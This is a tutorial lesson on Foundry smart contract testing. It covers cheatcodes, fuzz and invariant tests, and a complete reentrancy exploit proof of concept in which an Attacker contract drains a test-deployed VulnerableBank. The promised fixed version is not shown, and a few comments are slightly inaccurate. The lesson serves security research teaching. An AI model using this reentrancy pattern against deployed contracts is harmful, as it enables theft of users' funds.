---
layout: lesson
title: "Foundry Testing Deep Dive"
lesson_id: "l3-2"
lesson_slug: "foundry-testing-deep-dive"
chapter_id: 3
lesson_order: 2
level: intermediate
time: "50 min"
---

<p>Foundry is the gold standard for smart contract testing in security research. Its cheatcodes let you manipulate blockchain state — impersonate any address, jump in time, fork mainnet, mock external contracts — all within a Solidity test. This lesson covers every important cheatcode, fuzz testing, invariant testing, and how to write a complete exploit proof-of-concept test that proves a vulnerability is real and exploitable.</p>

<div class="note info">
  <div class="note-title">&#x1F4D6; Why Foundry for Security Research?</div>
  <p>Foundry tests are written in Solidity — the same language as the contracts being tested. This means no context-switching between languages, and you can interact with contracts exactly as an attacker would: at the bytecode level, with full control over every execution parameter. The cheatcode system gives you god-mode access to the EVM that would be impossible in a real transaction.</p>
</div>

<h2>Test Contract Structure</h2>

<div class="example">
  <div class="example-header">&#x1F9EA; Basic Test Contract Anatomy</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT</span>
<span class="code-keyword">pragma solidity</span> ^<span class="code-number">0.8.20</span>;

<span class="code-keyword">import</span> <span class="code-string">"forge-std/Test.sol"</span>;      <span class="code-comment">// imports Test base + Vm cheatcode interface</span>
<span class="code-keyword">import</span> <span class="code-string">"../src/MyContract.sol"</span>;

<span class="code-keyword">contract</span> <span class="code-function">MyContractTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-function">MyContract</span> <span class="code-keyword">public</span> target;
    <span class="code-keyword">address</span> alice = <span class="code-function">makeAddr</span>(<span class="code-string">"alice"</span>);   <span class="code-comment">// deterministic test address</span>
    <span class="code-keyword">address</span> bob   = <span class="code-function">makeAddr</span>(<span class="code-string">"bob"</span>);

    <span class="code-comment">// setUp() runs BEFORE every test function</span>
    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        target = <span class="code-keyword">new</span> <span class="code-function">MyContract</span>();
        vm.<span class="code-function">deal</span>(alice, <span class="code-number">100</span> ether);
        vm.<span class="code-function">deal</span>(bob, <span class="code-number">50</span> ether);
    }

    <span class="code-comment">// test_*: normal test — must not revert to pass</span>
    <span class="code-keyword">function</span> <span class="code-function">test_BasicDeposit</span>() <span class="code-keyword">public</span> { ... }

    <span class="code-comment">// testFuzz_*: fuzz test — Foundry generates random inputs</span>
    <span class="code-keyword">function</span> <span class="code-function">testFuzz_Deposit</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">public</span> { ... }

    <span class="code-comment">// testFail_*: PASSES if the function REVERTS (inverse assertion)</span>
    <span class="code-keyword">function</span> <span class="code-function">testFail_UnauthorizedAccess</span>() <span class="code-keyword">public</span> {
        vm.<span class="code-function">prank</span>(alice);
        target.<span class="code-function">adminFunction</span>();  <span class="code-comment">// expected to revert — test passes if it does</span>
    }
}</code></div>
</div>

<h2>Core Cheatcodes — Address and Value Manipulation</h2>

<div class="example">
  <div class="example-header">&#x1F3AE; vm.prank, vm.deal, vm.startPrank</div>
  <div class="example-code"><code><span class="code-comment">// vm.prank(addr): sets msg.sender for the NEXT call only</span>
vm.<span class="code-function">prank</span>(alice);
target.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();   <span class="code-comment">// msg.sender = alice for this call</span>
<span class="code-comment">// After the call, msg.sender reverts to test contract address</span>

<span class="code-comment">// vm.startPrank(addr): sets msg.sender for ALL subsequent calls</span>
vm.<span class="code-function">startPrank</span>(alice);
target.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();   <span class="code-comment">// msg.sender = alice</span>
target.<span class="code-function">stake</span>();                        <span class="code-comment">// msg.sender = alice</span>
target.<span class="code-function">vote</span>(proposalId);               <span class="code-comment">// msg.sender = alice</span>
vm.<span class="code-function">stopPrank</span>();                         <span class="code-comment">// stop impersonation</span>

<span class="code-comment">// vm.prank with tx.origin (for testing tx.origin-based auth):</span>
vm.<span class="code-function">prank</span>(alice, alice);  <span class="code-comment">// msg.sender = alice, tx.origin = alice</span>

<span class="code-comment">// vm.deal: set ETH balance of any address</span>
vm.<span class="code-function">deal</span>(alice, <span class="code-number">1000</span> ether);
vm.<span class="code-function">deal</span>(address(target), <span class="code-number">0</span>);    <span class="code-comment">// drain contract ETH in tests</span>

<span class="code-comment">// vm.label: human-readable names in traces (-vvvv output)</span>
vm.<span class="code-function">label</span>(address(target), <span class="code-string">"MyContract"</span>);
vm.<span class="code-function">label</span>(alice, <span class="code-string">"Alice"</span>);</code></div>
</div>

<h2>Time and Block Cheatcodes</h2>

<div class="example">
  <div class="example-header">&#x23F0; vm.warp, vm.roll — Manipulating Time and Blocks</div>
  <div class="example-code"><code><span class="code-comment">// vm.warp: set block.timestamp to any value</span>
vm.<span class="code-function">warp</span>(<span class="code-number">1_700_000_000</span>);              <span class="code-comment">// unix timestamp</span>
<span class="code-function">assertEq</span>(block.timestamp, <span class="code-number">1_700_000_000</span>);

<span class="code-comment">// Common pattern: skip forward in time</span>
<span class="code-keyword">uint256</span> lockEnd = block.timestamp + <span class="code-number">30 days</span>;
vm.<span class="code-function">warp</span>(lockEnd + <span class="code-number">1</span>);              <span class="code-comment">// jump past lock period</span>
target.<span class="code-function">withdraw</span>();                  <span class="code-comment">// should now succeed</span>

<span class="code-comment">// vm.roll: set block.number</span>
vm.<span class="code-function">roll</span>(<span class="code-number">19_500_000</span>);
<span class="code-function">assertEq</span>(block.number, <span class="code-number">19_500_000</span>);

<span class="code-comment">// Combined: simulate a full governance timeline</span>
vm.<span class="code-function">roll</span>(block.number + <span class="code-number">1</span>);            <span class="code-comment">// advance one block (for snapshot)</span>
target.<span class="code-function">propose</span>(calldata);
vm.<span class="code-function">roll</span>(block.number + <span class="code-number">50400</span>);       <span class="code-comment">// ~7 days of blocks</span>
target.<span class="code-function">castVote</span>(proposalId, <span class="code-number">1</span>);
vm.<span class="code-function">roll</span>(block.number + <span class="code-number">50400</span>);
target.<span class="code-function">execute</span>(proposalId);          <span class="code-comment">// full governance cycle tested</span></code></div>
</div>

<h2>Revert and Event Cheatcodes</h2>

<div class="example">
  <div class="example-header">&#x1F6AB; vm.expectRevert and vm.expectEmit</div>
  <div class="example-code"><code><span class="code-comment">// vm.expectRevert(): next call must revert (with any reason)</span>
vm.<span class="code-function">expectRevert</span>();
target.<span class="code-function">accessControlled</span>();

<span class="code-comment">// vm.expectRevert(bytes4): match custom error selector</span>
vm.<span class="code-function">expectRevert</span>(<span class="code-function">MyContract</span>.Unauthorized.selector);
vm.<span class="code-function">prank</span>(alice);
target.<span class="code-function">adminOnly</span>();

<span class="code-comment">// vm.expectRevert(abi.encodeWithSelector(...)): match custom error + args</span>
vm.<span class="code-function">expectRevert</span>(<span class="code-keyword">abi</span>.<span class="code-function">encodeWithSelector</span>(
    <span class="code-function">InsufficientBalance</span>.selector, <span class="code-number">100</span> ether, <span class="code-number">50</span> ether
));
target.<span class="code-function">withdraw</span>(<span class="code-number">100</span> ether);

<span class="code-comment">// vm.expectEmit(checkTopic1, checkTopic2, checkTopic3, checkData):</span>
vm.<span class="code-function">expectEmit</span>(<span class="code-keyword">true</span>, <span class="code-keyword">true</span>, <span class="code-keyword">false</span>, <span class="code-keyword">true</span>);
<span class="code-keyword">emit</span> <span class="code-function">MyContract</span>.Transfer(alice, bob, <span class="code-number">100e18</span>);  <span class="code-comment">// expected event</span>
vm.<span class="code-function">prank</span>(alice);
target.<span class="code-function">transfer</span>(bob, <span class="code-number">100e18</span>);  <span class="code-comment">// actual call — must emit matching event</span>

<span class="code-comment">// vm.expectRevert with string (legacy OZ pattern):</span>
vm.<span class="code-function">expectRevert</span>(<span class="code-string">"Ownable: caller is not the owner"</span>);</code></div>
</div>

<h2>Snapshot and Mock Cheatcodes</h2>

<div class="example">
  <div class="example-header">&#x1F4F8; vm.snapshot, vm.revertTo, vm.mockCall</div>
  <div class="example-code"><code><span class="code-comment">// vm.snapshot(): save the entire EVM state</span>
<span class="code-keyword">uint256</span> snapshot = vm.<span class="code-function">snapshot</span>();

<span class="code-comment">// Do some state-changing operations</span>
target.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();
target.<span class="code-function">stake</span>();

<span class="code-comment">// vm.revertTo(): restore state to the snapshot</span>
vm.<span class="code-function">revertTo</span>(snapshot);
<span class="code-comment">// Now state is back to exactly where it was at snapshot time</span>

<span class="code-comment">// vm.mockCall(): mock an external contract call</span>
<span class="code-comment">// Useful when you don't have the external contract deployed</span>
vm.<span class="code-function">mockCall</span>(
    oracleAddress,
    <span class="code-keyword">abi</span>.<span class="code-function">encodeWithSelector</span>(IOracle.<span class="code-function">getPrice</span>.selector),
    <span class="code-keyword">abi</span>.<span class="code-function">encode</span>(<span class="code-keyword">uint256</span>(<span class="code-number">2000e8</span>))   <span class="code-comment">// mock returns $2000</span>
);
<span class="code-keyword">uint256</span> price = target.<span class="code-function">getLatestPrice</span>();  <span class="code-comment">// uses mock oracle</span>
<span class="code-function">assertEq</span>(price, <span class="code-number">2000e8</span>);

<span class="code-comment">// vm.clearMockedCalls(): remove all active mocks</span>
vm.<span class="code-function">clearMockedCalls</span>();</code></div>
</div>

<h2>Fuzz Testing</h2>

<div class="example">
  <div class="example-header">&#x1F3B2; Fuzz Testing — Random Input Generation</div>
  <div class="example-code"><code><span class="code-comment">// Foundry runs fuzz tests 256 times by default (configurable)</span>
<span class="code-comment">// Each run gets random values for all function parameters</span>

<span class="code-keyword">function</span> <span class="code-function">testFuzz_DepositAndWithdraw</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">public</span> {
    <span class="code-comment">// vm.assume(): skip this input if condition is false</span>
    <span class="code-comment">// Foundry will try a different random value instead</span>
    vm.<span class="code-function">assume</span>(amount &gt; <span class="code-number">0</span>);
    vm.<span class="code-function">assume</span>(amount &lt;= <span class="code-number">100</span> ether);

    vm.<span class="code-function">deal</span>(alice, amount);
    vm.<span class="code-function">prank</span>(alice);
    target.<span class="code-function">deposit</span>{value: amount}();

    <span class="code-function">assertEq</span>(target.<span class="code-function">balanceOf</span>(alice), amount);

    vm.<span class="code-function">prank</span>(alice);
    target.<span class="code-function">withdraw</span>(amount);

    <span class="code-function">assertEq</span>(target.<span class="code-function">balanceOf</span>(alice), <span class="code-number">0</span>);
    <span class="code-function">assertEq</span>(alice.balance, amount);
}

<span class="code-comment">// bound(): clamp values to a range (better than vm.assume for numbers)</span>
<span class="code-keyword">function</span> <span class="code-function">testFuzz_BoundedAmount</span>(<span class="code-keyword">uint256</span> rawAmount) <span class="code-keyword">public</span> {
    <span class="code-comment">// bound() maps any uint256 to [1, 100 ether] range</span>
    <span class="code-keyword">uint256</span> amount = <span class="code-function">bound</span>(rawAmount, <span class="code-number">1</span>, <span class="code-number">100</span> ether);
    <span class="code-comment">// More efficient than vm.assume — never skips a run</span>
}</code></div>
</div>

<h2>Invariant Testing</h2>

<div class="example">
  <div class="example-header">&#x1F50D; Invariant Testing — Finding Edge Cases Automatically</div>
  <div class="example-code"><code><span class="code-comment">// Invariant tests: Foundry randomly calls ALL public functions</span>
<span class="code-comment">// and checks invariants after each sequence of calls</span>

<span class="code-keyword">contract</span> <span class="code-function">BankInvariantTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-function">Bank</span> bank;

    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        bank = <span class="code-keyword">new</span> <span class="code-function">Bank</span>();
        <span class="code-comment">// targetContract: which contracts to call randomly</span>
        <span class="code-function">targetContract</span>(address(bank));
    }

    <span class="code-comment">// invariant_*: must hold after ANY sequence of calls</span>
    <span class="code-keyword">function</span> <span class="code-function">invariant_ETHBalanceEqualsDeposits</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// The contract's ETH balance must always equal total deposits</span>
        <span class="code-function">assertEq</span>(
            address(bank).balance,
            bank.<span class="code-function">totalDeposits</span>(),
            <span class="code-string">"ETH balance != total deposits"</span>
        );
    }

    <span class="code-keyword">function</span> <span class="code-function">invariant_NoUserOverdraft</span>() <span class="code-keyword">public</span> {
        <span class="code-comment">// No user's balance should ever go negative</span>
        <span class="code-keyword">address</span>[] <span class="code-keyword">memory</span> users = bank.<span class="code-function">getUsers</span>();
        <span class="code-keyword">for</span> (<span class="code-keyword">uint</span> i = <span class="code-number">0</span>; i &lt; users.length; i++) {
            <span class="code-function">assertGe</span>(bank.<span class="code-function">balances</span>(users[i]), <span class="code-number">0</span>);
        }
    }
}</code></div>
</div>

<h2>Complete Exploit Test: Vulnerable → Exploit → Fixed</h2>

<div class="example">
  <div class="example-header">&#x1F4A5; Full PoC Test — Reentrancy Exploit</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">Attacker</span> {
    <span class="code-function">VulnerableBank</span> <span class="code-keyword">immutable</span> bank;
    <span class="code-keyword">uint256</span> <span class="code-keyword">public</span> stolenAmount;

    <span class="code-keyword">constructor</span>(<span class="code-function">VulnerableBank</span> _bank) payable {
        bank = _bank;
    }

    <span class="code-keyword">function</span> <span class="code-function">attack</span>() <span class="code-keyword">external</span> {
        bank.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();
        bank.<span class="code-function">withdraw</span>();
    }

    <span class="code-comment">// receive() called when bank sends ETH — reenters before state update</span>
    <span class="code-keyword">receive</span>() <span class="code-keyword">external payable</span> {
        stolenAmount += msg.value;
        <span class="code-keyword">if</span> (address(bank).balance &gt;= <span class="code-number">1</span> ether) {
            bank.<span class="code-function">withdraw</span>();  <span class="code-comment">// recursive reentrant call</span>
        }
    }
}

<span class="code-keyword">contract</span> <span class="code-function">ReentrancyTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-keyword">function</span> <span class="code-function">test_ReentrancyExploit</span>() <span class="code-keyword">public</span> {
        <span class="code-function">VulnerableBank</span> bank = <span class="code-keyword">new</span> <span class="code-function">VulnerableBank</span>();
        vm.<span class="code-function">deal</span>(address(bank), <span class="code-number">10</span> ether);   <span class="code-comment">// simulate other users' deposits</span>

        <span class="code-function">Attacker</span> attacker = <span class="code-keyword">new</span> <span class="code-function">Attacker</span>{value: <span class="code-number">1</span> ether}(bank);
        attacker.<span class="code-function">attack</span>();

        <span class="code-comment">// Attacker drained the entire bank with 1 ETH deposit</span>
        <span class="code-function">assertGt</span>(attacker.stolenAmount, <span class="code-number">1</span> ether, <span class="code-string">"exploit failed"</span>);
        <span class="code-function">assertEq</span>(address(bank).balance, <span class="code-number">0</span>, <span class="code-string">"bank not drained"</span>);
    }
}</code></div>
</div>

<h2>Assertion Helpers and Debug Tools</h2>

<div class="example tryit">
  <div class="example-header">&#x270F;&#xFE0F; Try It — Assertions and Traces</div>
  <div class="example-code"><code><span class="code-comment">// Common assertions:</span>
<span class="code-function">assertEq</span>(a, b);              <span class="code-comment">// a == b</span>
<span class="code-function">assertEq</span>(a, b, <span class="code-string">"message"</span>);  <span class="code-comment">// with failure message</span>
<span class="code-function">assertGt</span>(a, b);              <span class="code-comment">// a > b</span>
<span class="code-function">assertLt</span>(a, b);              <span class="code-comment">// a < b</span>
<span class="code-function">assertGe</span>(a, b);              <span class="code-comment">// a >= b</span>
<span class="code-function">assertLe</span>(a, b);              <span class="code-comment">// a <= b</span>
<span class="code-function">assertTrue</span>(condition);
<span class="code-function">assertFalse</span>(condition);
<span class="code-function">assertApproxEqAbs</span>(a, b, delta);  <span class="code-comment">// |a - b| <= delta (for floating point)</span>
<span class="code-function">assertApproxEqRel</span>(a, b, pct);    <span class="code-comment">// relative tolerance (1e18 = 100%)</span>

<span class="code-comment">// console.log inside contract (imports forge-std/console.sol):</span>
<span class="code-keyword">import</span> <span class="code-string">"forge-std/console.sol"</span>;
console.<span class="code-function">log</span>(<span class="code-string">"balance:"</span>, balance);
console.<span class="code-function">logAddress</span>(owner);
console.<span class="code-function">logBytes32</span>(hash);

<span class="code-comment">// Run tests with full traces:</span>
<span class="code-comment">// forge test --match-test test_ReentrancyExploit -vvvv</span>
<span class="code-comment">// -v   = show pass/fail</span>
<span class="code-comment">// -vv  = show events</span>
<span class="code-comment">// -vvv = show call traces</span>
<span class="code-comment">// -vvvv = show everything including internal calls</span>

<span class="code-comment">// Gas snapshots for optimization:</span>
<span class="code-comment">// forge snapshot  → creates .gas-snapshot file</span>
<span class="code-comment">// forge snapshot --check  → fails if gas changed</span></code></div>
</div>

<h2>Cheatcode Quick-Reference</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Cheatcode</th><th>What It Does</th><th>Scope</th><th>Common Use Case</th></tr>
  </thead>
  <tbody>
    <tr><td>vm.prank(addr)</td><td>Set msg.sender for next call</td><td>One call</td><td>Simulate user/attacker</td></tr>
    <tr><td>vm.startPrank(addr)</td><td>Set msg.sender persistently</td><td>Until stopPrank()</td><td>Multi-call user simulation</td></tr>
    <tr><td>vm.deal(addr, n)</td><td>Set ETH balance</td><td>Immediate</td><td>Fund test accounts</td></tr>
    <tr><td>vm.warp(ts)</td><td>Set block.timestamp</td><td>Immediate</td><td>Test time-locked functions</td></tr>
    <tr><td>vm.roll(n)</td><td>Set block.number</td><td>Immediate</td><td>Test block-based logic</td></tr>
    <tr><td>vm.expectRevert()</td><td>Assert next call reverts</td><td>Next call</td><td>Access control tests</td></tr>
    <tr><td>vm.expectEmit()</td><td>Assert event is emitted</td><td>Next call</td><td>Event emission tests</td></tr>
    <tr><td>vm.mockCall()</td><td>Mock external call response</td><td>Until clearMockedCalls()</td><td>Isolated unit tests</td></tr>
    <tr><td>vm.snapshot()</td><td>Save EVM state</td><td>Returns uint256 id</td><td>Test multiple scenarios</td></tr>
    <tr><td>vm.store(addr,slot,val)</td><td>Write directly to storage slot</td><td>Immediate</td><td>Set mapping values in tests</td></tr>
  </tbody>
</table>

<div class="note info">
  <div class="note-title">&#x1F4D6; testFail_ vs vm.expectRevert()</div>
  <p><code>testFail_</code> functions pass if the entire test reverts — but they don't let you verify the revert reason. <code>vm.expectRevert(selector)</code> is strictly better: it verifies the specific error, not just that something reverted. A test using <code>testFail_</code> could pass even if the wrong function reverts for the wrong reason. Always prefer <code>vm.expectRevert()</code> with a specific selector for meaningful access control tests.</p>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; vm.assume() vs bound() for Fuzz Tests</div>
  <p><code>vm.assume(condition)</code> skips the current fuzz input if the condition is false — Foundry generates another random value and tries again. If too many inputs are rejected (more than 65,535 by default), the test fails with "too many rejections." Use <code>bound(value, min, max)</code> instead — it mathematically maps any uint256 into a valid range without rejection, making fuzz tests much more efficient for bounded numeric inputs.</p>
</div>

<div class="note tip">
  <div class="note-title">&#x1F4A1; Always Label Addresses in Tests</div>
  <p>When a test fails, Foundry traces show raw addresses like <code>0x0000000000000000000000000000000000000001</code>. Adding <code>vm.label(addr, "Alice")</code> in <code>setUp()</code> transforms all traces for that address to show "Alice" instead. This makes reading <code>-vvvv</code> traces dramatically faster during debugging. Use <code>makeAddr("name")</code> to create labeled addresses upfront with <code>address = makeAddr("name")</code>.</p>
</div>

<h2>Key Takeaways</h2>

<ul>
  <li>Test functions are named <code>test_*()</code> for normal tests, <code>testFuzz_*()</code> for fuzz, and <code>testFail_*()</code> for tests that must revert. <code>setUp()</code> runs fresh before each test.</li>
  <li><code>vm.prank(addr)</code> impersonates an address for one call; <code>vm.startPrank(addr)</code> persists until <code>vm.stopPrank()</code>. Use these to simulate different users and attackers.</li>
  <li><code>vm.warp(timestamp)</code> and <code>vm.roll(blockNum)</code> let you simulate governance timelines, lock periods, and time-based vulnerabilities without waiting for real blocks.</li>
  <li><code>vm.expectRevert(selector)</code> and <code>vm.expectEmit()</code> are essential for verifying that access control fails correctly and events fire with correct values.</li>
  <li>Fuzz tests use <code>bound()</code> to clamp inputs to valid ranges (preferred) or <code>vm.assume()</code> to skip invalid inputs. Run with increased count via <code>FOUNDRY_FUZZ_RUNS=10000</code>.</li>
  <li>Invariant tests have Foundry randomly call all public functions and verify protocol invariants — they find edge cases that targeted unit tests miss.</li>
  <li>Use <code>-vvvv</code> traces when a test fails to see the full call chain, which function reverted, and what values were passed at each level.</li>
</ul>

<div class="resources">
  <a href="https://book.getfoundry.sh/" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DA;</div>
    <div class="resource-content">
      <div class="resource-type">Documentation</div>
      <div class="resource-title">Foundry Book — Complete Reference</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://book.getfoundry.sh/forge/cheatcodes" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F3AE;</div>
    <div class="resource-content">
      <div class="resource-type">Reference</div>
      <div class="resource-title">Foundry Book — All Cheatcodes Reference</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://book.getfoundry.sh/forge/invariant-testing" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F527;</div>
    <div class="resource-content">
      <div class="resource-type">Guide</div>
      <div class="resource-title">Foundry Book — Invariant Testing Guide</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/patrickd-/solidity-fuzzing-boilerplate" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DD;</div>
    <div class="resource-content">
      <div class="resource-type">Template</div>
      <div class="resource-title">Solidity Fuzzing Boilerplate — Fuzz Test Patterns</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/PaulRBerg/foundry-template" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DD;</div>
    <div class="resource-content">
      <div class="resource-type">Template</div>
      <div class="resource-title">Paul R Berg's Foundry Template — Production Test Setup</div>
    </div>
    <span class="resource-arrow">→</span>
  </a>
</div>
